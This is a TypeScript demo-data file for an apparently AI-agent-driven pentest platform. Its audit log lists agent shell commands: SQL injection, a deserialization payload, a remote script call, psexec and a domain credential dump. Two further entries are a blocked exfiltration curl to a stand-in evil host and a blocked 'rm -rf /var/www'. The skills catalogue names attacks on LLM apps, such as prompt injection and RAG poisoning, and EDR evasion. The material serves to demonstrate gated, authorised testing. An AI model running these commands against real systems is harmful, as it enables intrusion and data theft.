  { worker: "work#9", input_tokens: 82000, output_tokens: 5100, cache_read_tokens: 56000, cache_write_tokens: 8000 },
  { worker: "work#10", input_tokens: 46000, output_tokens: 3200, cache_read_tokens: 30000, cache_write_tokens: 4500 },
  { worker: "work#11", input_tokens: 96000, output_tokens: 6200, cache_read_tokens: 64000, cache_write_tokens: 9500 },
  { worker: "work#12", input_tokens: 108000, output_tokens: 6800, cache_read_tokens: 72000, cache_write_tokens: 10000 },
  { worker: "work#13", input_tokens: 144000, output_tokens: 9200, cache_read_tokens: 96000, cache_write_tokens: 14000 },
];

// Mirrors TokenStatsBySession: completed usage is keyed by the stable UI session
// (main | plan | intent:<id>) instead of the reusable work#N executor name.
export const tokenSessions: SessionTokenUsage[] = (() => {
  const totals = new Map<string, SessionTokenUsage>();
  for (const item of activity) {
    if (item.kind !== "result") continue;
    let session = "";
    if (item.worker === "mainagent") session = "main";
    else if (item.worker === "planner") session = "plan";
    else if (item.intent_id) session = `intent:${item.intent_id}`;
    if (!session) continue;
    const current = totals.get(session) ?? {
      session,
      input_tokens: 0,
      output_tokens: 0,
      cache_read_tokens: 0,
      cache_write_tokens: 0,
    };
    current.input_tokens += item.input_tokens ?? 0;
    current.output_tokens += item.output_tokens ?? 0;
    current.cache_read_tokens += item.cache_read_tokens ?? 0;
    current.cache_write_tokens += item.cache_write_tokens ?? 0;
    totals.set(session, current);
  }
  return [...totals.values()];
})();

export const tokenTotal: TokenTotal = grandTotal;

export const dailyTokens: DailyTokenBucket[] = Array.from({ length: 30 }, (_, i) => {
  const d = new Date();
  d.setUTCDate(d.getUTCDate() - (29 - i));
  const wave = 40000 + Math.round(30000 * Math.abs(Math.sin(i / 3)));
  return {
    date: d.toISOString().slice(0, 10),
    input_tokens: wave,
    output_tokens: Math.round(wave * 0.08),
    cache_read_tokens: Math.round(wave * 0.7),
    cache_write_tokens: Math.round(wave * 0.12),
  };
});

export const convTokens: ConvTokenSummary[] = [
  {
    llm_profile_id: 1,
    created_at: T("2026-07-25T10:00:00Z"),
    input_tokens: 42000,
    output_tokens: 3800,
    cache_read_tokens: 26000,
    cache_write_tokens: 5200,
  },
  {
    llm_profile_id: 2,
    created_at: T("2026-07-24T16:00:00Z"),
    input_tokens: 18000,
    output_tokens: 1600,
    cache_read_tokens: 9000,
    cache_write_tokens: 2100,
  },
];

// ── Traffic ──────────────────────────────────────────────────────────────────
const exchanges = [
  ["x-1", "www.acme.example", "GET", "https://www.acme.example/", 200, "text/html", 48213],
  ["x-2", "www.acme.example", "GET", "https://www.acme.example/search?q=test", 200, "text/html", 5120],
  ["x-3", "www.acme.example", "GET", "https://www.acme.example/.git/HEAD", 200, "text/plain", 23],
  ["x-4", "admin.acme.example", "GET", "https://admin.acme.example/login", 200, "text/html", 12044],
  ["x-5", "admin.acme.example", "POST", "https://admin.acme.example/login", 302, "text/html", 0],
  ["x-6", "admin.acme.example", "GET", "https://admin.acme.example/dashboard", 200, "text/html", 33120],
  ["x-7", "admin.acme.example", "GET", "https://admin.acme.example/api/users?page=1", 200, "application/json", 8842],
  ["x-8", "api.acme.example", "GET", "https://api.acme.example/v1/orders?id=1001", 200, "application/json", 640],
  ["x-9", "api.acme.example", "GET", "https://api.acme.example/v1/orders?id=1002", 200, "application/json", 655],
  ["x-10", "api.acme.example", "GET", "https://api.acme.example/v1/users/me", 200, "application/json", 312],
  ["x-11", "api.acme.example", "GET", "https://api.acme.example/v1/admin", 401, "application/json", 45],
  ["x-12", "shop.acme.example", "GET", "https://shop.acme.example/checkout", 200, "text/html", 21990],
  ["x-13", "shop.acme.example", "POST", "https://shop.acme.example/pay", 200, "application/json", 128],
  ["x-14", "www.acme.example", "GET", "https://www.acme.example/robots.txt", 200, "text/plain", 88],
  ["x-15", "shop.acme.example", "POST", "https://shop.acme.example/api/import", 500, "application/json", 2048],
  ["x-16", "shop.acme.example", "POST", "https://shop.acme.example/api/import", 200, "application/json", 0],
  ["x-17", "10.10.10.20", "GET", "http://10.10.10.20:8080/script", 200, "text/html", 14200],
  ["x-18", "10.10.10.20", "POST", "http://10.10.10.20:8080/scriptText", 200, "text/plain", 86],
  ["x-19", "10.10.10.10", "POST", "https://10.10.10.10:445/psexec", 200, "application/octet-stream", 0],
] as const;

export const traffic: TrafficResp = {
  enabled: true,
  proxy: ":8788",
  count: exchanges.length,
  total: exchanges.length,
  page: 0,
  size: 100,
  exchanges: exchanges.map(([id, host, method, url, status, ct, len], i) => ({
    id,
    host,
    method,
    url,
    status,
    content_type: ct,
    resp_len: len,
    ts: T(`2026-07-26T0${1 + (i % 3)}:${String(10 + i).padStart(2, "0")}:00Z`),
  })),
};

// Distinct hosts with counts, derived from the exchanges above (target picker).
const hostCounts: Record<string, number> = {};
for (const [, host] of exchanges) hostCounts[host] = (hostCounts[host] ?? 0) + 1;
export const trafficHosts: TrafficHost[] = Object.entries(hostCounts).map(([host, count]) => ({ host, count }));

export const trafficDetail: TrafficDetail = {
  req: `GET /v1/orders?id=1002 HTTP/1.1
Host: api.acme.example
Authorization: Bearer eyJhbGciOiJIUzI1NiJ9...
User-Agent: 4ZRECO-worker/1.0
Accept: application/json

`,
  resp: `HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 655

{
  "order_id": 1002,
  "user_id": 77,
  "amount": 1299.00,
  "address": "北京市朝阳区 ****",
  "phone": "138****6021",
  "items": [{ "sku": "A-100", "qty": 1 }]
}`,
};

// ── Security / Audit ─────────────────────────────────────────────────────────
export const audit: Audit = {
  attributions: { allow: 312, block: 9 },
  entries: [
    {
      ts: T("2026-07-26T03:33:00Z"),
      tool: "bash",
      action: "allow",
      command: "curl -s -d 'username=admin...' https://admin.acme.example/login",
    },
    {
      ts: T("2026-07-26T03:57:00Z"),
      tool: "bash",
      action: "allow",
      command: "curl -s -b 'session=...' https://admin.acme.example/api/users",
    },
    {
      ts: T("2026-07-26T02:10:00Z"),
      tool: "bash",
      action: "block",
      reason: "目标越界：out.evil.example 不在 scope 内",
      command: "curl https://out.evil.example/exfil",
    },
    {
      ts: T("2026-07-25T22:03:00Z"),
      tool: "bash",
      action: "allow",
      command: "sqlmap -u 'https://www.acme.example/search?q=1' --batch",
    },
    {
      ts: T("2026-07-25T21:00:00Z"),
      tool: "bash",
      action: "block",
      reason: "破坏性命令门控：rm -rf 被拒绝",
      command: "rm -rf /var/www",
    },
    {
      ts: T("2026-07-25T20:30:00Z"),
      tool: "bash",
      action: "allow",
      command: "git-dumper https://www.acme.example/.git/ /tmp/acme",
    },
    {
      ts: T("2026-07-25T15:20:00Z"),
      tool: "bash",
      action: "allow",
      command:
        "curl -s -H 'Content-Type: application/json' -d '{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\"...}' https://shop.acme.example/api/import",
    },
    {
      ts: T("2026-07-25T21:40:00Z"),
      tool: "bash",
      action: "allow",
      command: "curl -s -d 'script=println+\"whoami\"...' http://10.10.10.20:8080/scriptText",
    },
    {
      ts: T("2026-07-26T00:00:00Z"),
      tool: "bash",
      action: "allow",
      command: "impacket-psexec acme.local/svc_deploy@10.10.10.10",
    },
    {
      ts: T("2026-07-26T00:05:00Z"),
      tool: "bash",
      action: "block",
      reason: "数据外泄门控：secretsdump 需人工审批",
      command: "impacket-secretsdump acme.local/svc_deploy@10.10.10.10 -just-dc",
    },
    {
      ts: T("2026-07-26T00:06:00Z"),
      tool: "bash",
      action: "allow",
      command: "impacket-secretsdump acme.local/svc_deploy@10.10.10.10 -just-dc  # 已审批放行",
    },
  ],
};

// ── LLM profiles ─────────────────────────────────────────────────────────────
export const llmProfiles: LLMProfile[] = [
  {
    id: "1",
    name: "Claude Opus 4.8",
    format: "anthropic",
    model: "claude-opus-4-8",
    api_key_hint: "••••••••",
    rate_per_second: 0,
    rate_per_minute: 0,
    context_window_k: 1000,
    thinking_type: "enabled",
    reasoning_effort: "high",
    is_default: true,
    priority: 0,
    pool_exclude: false,
    // anthropic 的字段名固定，故 max_tokens_field 恒为空。
    max_tokens: 0,
    max_tokens_field: "",
  },
  {
    id: "2",
    name: "DeepSeek V4",
    format: "openai",
    base_url: "https://api.deepseek.com",
    model: "deepseek-v4-flash",
    api_key_hint: "••••••••",
    rate_per_second: 0,
    rate_per_minute: 60,
    context_window_k: 128,
    thinking_type: "",
    reasoning_effort: "",
    is_default: false,
    priority: 10,
    pool_exclude: false,
    // openai 格式 + 推理模型：上限走 max_completion_tokens。
    max_tokens: 8192,
    max_tokens_field: "max_completion_tokens",
  },
];

// 新建向导的厂商预设（真实后端由 /llm/presets 下发）。只列演示够用的几类，
// 模型 ID 沿用上面 llmProfiles 已出现的，不另造。
export const llmPresets: LLMPreset[] = [
  {
    id: "anthropic-official",
    name: "Anthropic",
    category: "official",
    format: "anthropic",
    base_url: "https://api.anthropic.com",
    auth_note: "在 console.anthropic.com 创建 API Key 后粘贴到下方。",
    note: "Claude 系列，走 x-api-key 头。",
    models: [
      { id: "claude-opus-4-8", context_k: 1000, reasoning: true },
      { id: "claude-haiku-4-5", context_k: 200 },
    ],
  },
  {
    id: "deepseek-official",
    name: "DeepSeek",
    category: "official",
    format: "openai",
    base_url: "https://api.deepseek.com",
    auth_note: "在 platform.deepseek.com 创建 API Key。",
    note: "OpenAI 兼容协议。",
    models: [{ id: "deepseek-v4-flash", context_k: 128, reasoning: true }],
  },
  {
    id: "custom-relay",
    name: "自定义中转站",
    category: "custom",
    format: "openai",
    base_url: "",
    auth_note: "按中转站文档填写 Base URL 与 Key。",
    note: "one-api / new-api 等 OpenAI 兼容中转服务，地址手填。",
    models: [],
  },
];

export const llmConfig = {
  configured: true,
  provider: "anthropic",
  model: "claude-opus-4-8",
  base_url: "",
  proxy: "",
  key_set: true,
  rate_per_second: 0,
  rate_per_minute: 0,
  context_window_k: 1000,
  thinking_type: "enabled",
  reasoning_effort: "high",
};

// ── Agents ───────────────────────────────────────────────────────────────────
export const agents: Agent[] = [
  {
    id: "1001",
    key: "retester",
    name: "漏洞复测",
    role: "assistant",
    builtin: false,
    enabled: true,
    description: "从漏洞详情手动启动，保存独立复测结论",
    max_turns: 0,
    mcp_count: 0,
    skill_count: 0,
    tool_count: 2,
  },
  {
    id: "1",
    key: "goals",
    name: "目标拆解器",
    role: "goals",
    builtin: true,
    enabled: true,
    description: "把任务目标拆成可探索的子目标",
    max_turns: 8,
    mcp_count: 0,
    skill_count: 1,
    tool_count: 3,
  },
  {
    id: "2",
    key: "planner",
    name: "规划者",
    role: "planner",
    builtin: true,
    enabled: true,
    description: "读探索路线、判断目标达成、生成意图",
    max_turns: 0,
    mcp_count: 1,
    skill_count: 2,
    tool_count: 9,
  },
  {
    id: "3",
    key: "mainagent",
    name: "主 Agent",
    role: "mainagent",
    builtin: true,
    enabled: true,
    description: "人在环路对话，注入 hint / 高优意图",
    max_turns: 0,
    web_search: true,
    mcp_count: 2,
    skill_count: 3,
    tool_count: 11,
  },
  {
    id: "4",
    key: "worker",
    name: "Work Agent",
    role: "worker",
    builtin: true,
    enabled: true,
    description: "claim 意图 → 跑 Kali 工具 → 图写回",
    max_turns: 40,
    run_seconds: 1800,
    web_search: false,
    interactive_shell: true,
    mcp_count: 2,
    skill_count: 3,
    tool_count: 14,
  },
  {
    id: "5",
    key: "recon-bot",
    name: "侦察机器人（自定义）",
    role: "custom",
    builtin: false,
    enabled: true,
    description: "定时对新资产做被动侦察",
    max_turns: 12,
    mcp_count: 1,
    skill_count: 1,
    tool_count: 4,
  },
];

const promptVars: PromptVar[] = [
  { name: "Goal", description: "当前任务目标", example: "拿到 acme.example 后台管理权限", source: "runtime" },
  { name: "AssetSummary", description: "资产图概览", example: "6 子域 / 3 IP / 4 应用 / 4 端点", source: "distilled" },
  { name: "RouteHint", description: "探索路线提示", example: "优先后台与 API 越权面", source: "exploration" },
];

const promptVersions: PromptVersion[] = [
  { version: 3, ts: T("2026-07-25T10:00:00Z"), note: "加强越权探测引导", template_text: L("你是 4ZRECO 的规划者……","You are 4ZRECO's planner…","Ты — планировщик 4ZRECO…","あなたは 4ZRECO のプランナー……","당신은 4ZRECO의 플래너……") },
  { version: 2, ts: T("2026-07-20T10:00:00Z"), note: "初版微调", template_text: L("你是 4ZRECO 的规划者(v2)……","You are 4ZRECO's planner (v2)…","Ты — планировщик 4ZRECO (v2)…","あなたは 4ZRECO のプランナー(v2)……","당신은 4ZRECO의 플래너(v2)……") },
];

export function agentDetail(key: string): AgentDetail {
  const a = agents.find((x) => x.key === key) ?? agents[1];
  return {
    agent: a,
    prompt: `你是 4ZRECO 的「${a.name}」。\n目标：{{.Goal}}\n资产概览：{{.AssetSummary}}\n路线提示：{{.RouteHint}}\n请基于以上信息推进探索，并通过工具把结果写回图。`,
    variables: promptVars,
    versions: promptVersions,
    visibility: { mcp: [1, 2], skill: ["api-recon", "playwright-cli"] },
    wrapup_prompt: "",
    wrapup_default: "时间/步数将尽，请总结已确认发现并标记意图终态。",
    wrapup_max_turns: 0,
    wrapup_max_turns_default: 3,
    task_timeout_wrapup_supported: a.key === "worker" || a.key === "planner",
    task_timeout_wrapup_default: "任务超时，请立即收尾并落库当前结论。",
    task_timeout_wrapup_max_turns_default: 2,
  };
}

// ── LLM 路由投影（只读，demo） ────────────────────────────────────────────────
// 形状与后端 /agents/{key}/llm-route 一致；运行期历史在演示数据里不存在，故
// 明确返回 no_records 与原因，而不是编造转跳记录。
const routeProfile = (profileID: string): LLMRouteProfile => {
  const member = llmPool.chain.find((c) => c.profile_id === profileID) ?? llmPool.chain[0];
  const prof = llmProfiles.find((p) => p.id === profileID);
  const effort = prof?.reasoning_effort ?? "";
  return {
    id: Number(member.profile_id),
    name: member.name,
    format: member.format,
    model: member.model,
    priority: member.priority,
    pool_exclude: false,
    has_key: true,
    availability: "ok",
    effort: effort || undefined,
    effort_source: effort ? "profile" : "unset",
  };
};

export function agentLLMRoute(key: string, taskID?: string): AgentLLMRoute {
  const detail = agentDetail(key);
  const binding = detail.agent.llm_profile_id;
  const bindingProfile = binding !== undefined ? routeProfile(String(binding)) : undefined;
  const globalProfile = routeProfile((llmProfiles.find((p) => p.is_default) ?? llmProfiles[0]).id);
  const task = taskID ? tasks.find((t) => t.id === taskID) : undefined;
  // 任务级配置链：优先级顺序是 pin > Agent 绑定 > 任务链 > 全局。
  const taskChainIds = task?.llm_profile_ids ?? [];
  const taskActiveId = task?.active_llm_profile_id ?? taskChainIds[0];
  const taskProfile = taskActiveId !== undefined ? routeProfile(String(taskActiveId)) : undefined;
  const roles = Object.fromEntries(
    ["mainagent", "planner", "worker", "goals", "chat"].map((role) => {
      const bound = agents.find((a) => a.key === role)?.llm_profile_id;
      const p = bound !== undefined ? routeProfile(String(bound)) : globalProfile;
      return [
        role,
        {
          agent_key: role,
          source: bound !== undefined ? "agent_binding" : "global_profile",
          available: true,
          availability: "ok" as const,
          profile_id: p.id,
          name: p.name,
          format: p.format,
          model: p.model,
          effort: p.effort,
          effort_source: p.effort_source,
        },
      ];
    }),
  );
  return {
    scope: task ? "task" : "static",
    agent: { key, name: detail.agent.name, kind: detail.agent.builtin ? "builtin" : "custom", binding: binding ?? null },
    task: task ? { id: task.id, name: task.name, status: task.status, created_at: task.created_unix ?? 0 } : undefined,
    precedence: [
      { layer: "pin", hit: false, reason: task ? "该任务未设置配置 pin" : "未选择任务" },
      {
        layer: "agent_binding",
        applies_to: key,
        hit: !!bindingProfile,
        profile: bindingProfile,
        reason: bindingProfile ? "Agent 显式绑定" : "未绑定",
      },
      {
        layer: "task_chain",
        hit: !!taskProfile,
        profile: taskProfile,
        reason: taskProfile
          ? `任务配置链激活（游标 #${taskProfile.id}）`
          : task
            ? "该任务没有显式配置链"
            : "未选择任务",
      },
      {
        layer: "global_profile",
        hit: !bindingProfile && !taskProfile,
        profile: globalProfile,
        reason: bindingProfile ? "被 Agent 绑定覆盖" : taskProfile ? "被任务配置链覆盖" : "全局激活配置",
      },
      { layer: "environment", hit: false, reason: "未配置环境变量覆盖" },
    ],
    roles,
    chain: taskChainIds.map((id, i) => ({
      profile_id: id,
      position: i,
      status: "ready",
      is_cursor: id === taskActiveId,
    })),
    active_profile_id: bindingProfile?.id ?? taskProfile?.id ?? globalProfile.id,
    failover_state: "default",
    pool: {
      enabled: llmPool.enabled,
      bind_fallback: llmPool.bind_fallback,
      order: "激活配置优先进池，其余按 priority 升序",
      wraps: "包裹 Agent 绑定与全局激活配置",
      members: llmPool.chain.map((c) => ({ ...c, has_key: true, in_chain: true })),
      note: "演示数据：池状态为静态快照，不代表实时健康度。",
    },
    failover_policy: {
      trigger: "仅额度/余额耗尽（402、quota、insufficient balance 等）",
      does_not_trigger: "429 限流、超时、5xx、网络错误",
      advance_rule: "按用户配置链顺序推进，耗尽后停在链尾",
      same_provider_retry: "同 provider 内重试与 thinking 降级不推进配置",
      pool_selection: "池只决定候选 provider，不改变用户链顺序",
    },
    history: {
      scope: task ? "task" : "recent_tasks",
      state: "no_records",
      items: [],
      has_more: false,
      retention_note: "演示数据不含审计记录。",
    },
    tasks: tasks.slice(0, 20).map((t) => ({
      id: t.id,
      name: t.name,
      status: t.status,
      created_at: t.created_unix ?? 0,
    })),
    observed_at: T("2026-07-26T04:00:00Z"),
    warnings: ["演示模式：运行期转跳历史不可用。"],
  };
}

// ── MCP ──────────────────────────────────────────────────────────────────────
export const mcpServers: MCPServer[] = [
  {
    id: 1,
    name: "shodan",
    transport: "http",
    url: "https://mcp.shodan.io/sse",
    args: [],
    env: {},
    enabled: true,
    tools: ["host_info", "search", "dns_resolve"],
    last_check_at: T("2026-07-26T03:57:00Z"),
    last_ok: true,
    last_latency_ms: 86,
    tool_count: 3,
  },
  {
    id: 9,
    name: "fofa",
    transport: "stdio",
    url: "",
    args: ["--directory", "mcp-servers/fofa", "run", "python", "fofa.py"],
    env: {
      FOFA_BASE_URL: "https://relay.example.com/api/v1/",
      FOFA_KEYS: "demo-key-1111\ndemo-key-2222",
    },
    enabled: true,
    tools: ["get_alerts", "search_prompt"],
    last_check_at: T("2026-08-02T09:12:00Z"),
    last_ok: true,
    last_latency_ms: 143,
    tool_count: 2,
  },
  {
    id: 2,
    name: "playwright",
    transport: "stdio",
    command: "npx",
    args: ["-y", "@playwright/mcp"],
    env: {},
    enabled: true,
    tools: ["browser_navigate", "browser_click", "browser_snapshot"],
    last_check_at: T("2026-07-26T03:57:00Z"),
    last_ok: true,
    last_latency_ms: 132,
    tool_count: 25,
  },
];

export const mcpToolsById: Record<number, MCPTool[]> = {
  1: [
    { name: "host_info", description: "查询某 IP 的 Shodan 主机信息" },
    { name: "search", description: "Shodan 搜索" },
    { name: "dns_resolve", description: "DNS 解析" },
  ],
  2: [
    { name: "browser_navigate", description: "浏览器打开 URL" },
    { name: "browser_click", description: "点击元素" },
    { name: "browser_snapshot", description: "抓取可访问性快照" },
  ],
};

// ── Skills ───────────────────────────────────────────────────────────────────
export const skills: SkillItem[] = [
  {
    "name": "active-directory-attack",
    "description": "目标存在 Windows 域环境、拿到域账号或内网 SMB/WinRM 可达时调用——域枚举、Kerberoast/AS-REP、委派、ADCS、DCSync、BloodHound 路径与 Exchange 攻击面。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "ai-llm-app-attack",
    "description": "目标包含 AI/LLM 应用（聊天机器人、RAG 知识库、Agent 平台、模型 API）时调用——提示注入、工具滥用、RAG 投毒、系统提示泄露、越权调用与成本攻击的验证路径。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "api-recon",
    "description": "收集网站API接口时调用该skill。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 12,
    "tasks": 2,
    "usage_agents": [
      "worker"
    ],
    "last_used": T("2026-07-21T09:12:00Z")
  },
  {
    "name": "api-security-testing",
    "description": "已有接口清单/流量/前端 JS 里的 API 时做接口安全测试调用——契约提取(api_contract)、双身份对照(auth_request)、响应差分(diff_responses)、越权/未授权/参数污染的验证路径。当意图涉及「测接口/越权/未授权访问/API」时使用。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "apk-reverse",
    "description": "Android APK 逆向。当目标只给了一个 APK/安装包，或需要分析 APP 的接口、签名算法、硬编码密钥、风控/证书校验/root 检测，以及重打包、Frida 动态 Hook、.so 分流时使用。覆盖 jadx/apktool/aapt/adb/frida/objection 的完整静态+动态链路；无真机时给出静态+流量模拟的替代路径。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md",
      "references"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "attack-surface-recon",
    "description": "任务开局或进入新资产域时做外部攻击面侦察时调用——备案/证书/whois/ASN 归属核实、子域与端口枚举、指纹与敏感文件发现、资产入库与覆盖规划。当意图涉及「侦察/资产发现/子域/指纹/扫端口」时使用。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "binary-mobile-reversing",
    "description": "目标有 APP(APK/IPA)、桌面客户端或需要逆向二进制找接口/密钥/漏洞时调用——静态分析、Jadx/apktool、移动端常见漏洞（硬编码密钥、导出组件、证书校验绕过、WebView），以及从逆向结果回到服务端测试的路径。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "cloud-attack-methods",
    "description": "目标使用云服务/容器/K8s，或拿到云凭据(AK/SK/Token)、发现 SSRF 与元数据服务时调用——云元数据利用、STS/IAM 提权、对象存储、K8s 逃逸、CI/CD 凭据链。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "component-vuln-intel",
    "description": "拿到组件指纹或版本号、要判断是否存在已知 CVE、找 PoC 或决定是否值得打时调用——平台内置漏洞情报（search_vulns/get_vuln/get_poc/scan_with_nuclei）的标准用法与版本区间判定、误报规避。当意图涉及「已知漏洞/CVE/版本匹配/PoC」时使用。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "mini-program",
    "description": "微信小程序渗透：wxapkg 解密解包、接口/密钥/云环境提取、登录态与越权、云开发、支付与开放能力、证据与报告",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md",
      "references"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "pentest-output-standards",
    "description": "撰写漏洞报告、整理任务总结、准备提交 SRC/CNVD/客户时调用——报告结构、全量证据附录、复现步骤、不脱敏要求、定级口径与 SRC 验收标准。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "pentest-verification",
    "description": "准备 record_fact / report_finding / 升级严重性之前调用——全量危害验证铁律：从“漏洞存在”推进到“可核验影响”，覆盖读/写/权限/数据量/不脱敏证据；任何要落库的结论都先过一遍这份清单。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "playwright-cli",
    "description": "Automate browser interactions, test web pages and work with Playwright tests.",
    "license": "AGPL-3.0",
    "mcps": [
      "playwright"
    ],
    "files": [
      "SKILL.md",
      "references"
    ],
    "calls": 7,
    "tasks": 2,
    "usage_agents": [
      "worker"
    ],
    "last_used": T("2026-07-21T09:12:00Z")
  },
  {
    "name": "redteam-ops",
    "description": "拿到初始访问或一个可用凭据后做后渗透时调用——提权、凭据收集、横向移动、域内专项、隧道与数据获取，以及每一步的证据与边界纪律。当 worker 意图涉及「后渗透/提权/横移/域/内网」时使用。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "redteam-opsec",
    "description": "需要控制行动痕迹与噪声（授权红队演练、蓝队对抗、避免触发封禁/WAF/EDR 时）调用——身份与基础设施隔离、流量节奏、日志与痕迹纪律。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "scopesentry",
    "description": "通过 ScopeSentry MCP 管理安全扫描平台（项目、任务、模板、资产、节点）。在用户提到 ScopeSentry、MCP、API Key、扫描任务、资产查询时使用。",
    "license": "AGPL-3.0",
    "mcps": [
      "scopesentry"
    ],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "smart-contract-audit",
    "description": "目标含 Solidity/智能合约、Web3 DApp、链上资产相关系统时调用——常见合约漏洞（重入/预言机/权限/签名）、审计工具(slither/mythril)、链上验证与影响判定。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "source-code-hunting",
    "description": "拿到目标源码/仓库（白盒或泄露源码）做代码审计时调用——危险 sink 定位、框架模式识别、git 历史挖掘、依赖 CVE、semgrep/gitleaks 用法与从代码到可利用性的验证路径。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "src-acceptance",
    "description": "提交 SRC/客户验收前调用——按接收方视角检查漏洞是否“证据完整、危害可验证、未脱敏、可复现”，列出会被退回的缺口并给出补齐动作。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "src-hunting",
    "description": "SRC 漏洞挖掘方法论库（MCP/知识库增强）。当任务涉及 SRC/众测、挖某集团/品牌/域名、找漏洞、越权/注入/逻辑漏洞、JS 逆向找接口、WAF 绕过、写漏洞报告、白盒审计时调用；也适用于「帮我测一下这个站」「这个平台有没有漏洞」。加载后按索引按需打开 references/ 与 rules/ 中的专题文件，不要通读。",
    "license": "AGPL-3.0",
    "mcps": [
      "fofa"
    ],
    "files": [
      "SKILL.md",
      "references",
      "rules"
    ],
    "calls": 18,
    "tasks": 4,
    "usage_agents": [
      "worker",
      "planner"
    ],
    "last_used": T("2026-07-20T09:12:00Z")
  },
  {
    "name": "vuln-hunting",
    "description": "在授权渗透测试中做「主动漏洞挖掘」时调用——不依赖已知 CVE，从目标的实际行为里找新漏洞（越权、逻辑缺陷、竞态、资源假设错误、组合利用等）。当规划者要派一条「深挖某功能/接口的未知漏洞」类意图、或 worker 发现某处行为可疑但查不到已知 CVE 时使用。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 6,
    "tasks": 2,
    "usage_agents": [
      "worker",
      "planner"
    ],
    "last_used": T("2026-07-22T09:12:00Z")
  },
  {
    "name": "web-attack-methods",
    "description": "对 Web 应用做注入、认证绕过、服务端与前端漏洞测试时调用——SQLi/命令注入/SSTI/XXE/SSRF/XSS/文件上传/LFI/反序列化/JWT/OAuth/SAML/NoSQL 的验证手法与绕过清单。当意图涉及「测注入/测越权/绕认证/传 shell/读文件」时使用。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 4,
    "tasks": 1,
    "usage_agents": [
      "worker"
    ],
    "last_used": T("2026-07-19T09:12:00Z")
  },
  {
    "name": "wireless-hardware-attack",
    "description": L("目标含 WiFi/蓝牙/无线设备、IoT 或物理硬件时调用——无线侦察、WPA 攻击路径、蓝牙/BLE、固件提取与硬件接口测试的基本路径。","Invoke when the target includes WiFi/Bluetooth/wireless devices, IoT or physical hardware — baseline paths for wireless recon, WPA attack routes, Bluetooth/BLE, firmware extraction and hardware interface testing.","Вызывать при наличии WiFi/Bluetooth/беспроводных устройств, IoT или физического железа — базовые пути радиоразведки, WPA, BLE, извлечения прошивок и тестов интерфейсов.","ターゲットに WiFi・Bluetooth・無線デバイス、IoT、物理ハードウェアが含まれる場合に呼出 — 無線偵察・WPA 攻撃経路・BLE・ファームウェア抽出・ハードウェアインターフェース検査の基本経路。","대상에 WiFi·블루투스·무선 장비, IoT 또는 물리 하드웨어가 포함될 때 호출 — 무선 정찰, WPA 공격 경로, 블루투스/BLE, 펌웨어 추출·하드웨어 인터페이스 테스트의 기본 경로."),
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "zero-day-research",
    "description": "要做补丁差分、堆栈/错误分析、协议 fuzz 或从行为异常推到 0day 时调用——假设驱动的研究路径、补丁比对方法、最小复现与影响面扩大。",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  }
];


export const skillCalls: SkillCall[] = [
  { ts: "2026-08-20T09:12:00Z", agent_key: "worker", task_id: 42, session_id: "", args_len: 128 },
  { ts: "2026-08-20T08:03:00Z", agent_key: "planner", task_id: 42, session_id: "", args_len: 0 },
  { ts: "2026-08-19T17:55:00Z", agent_key: "worker", task_id: 37, session_id: "", args_len: 64 },
];

export const missingSkills: MissingSkill[] = [
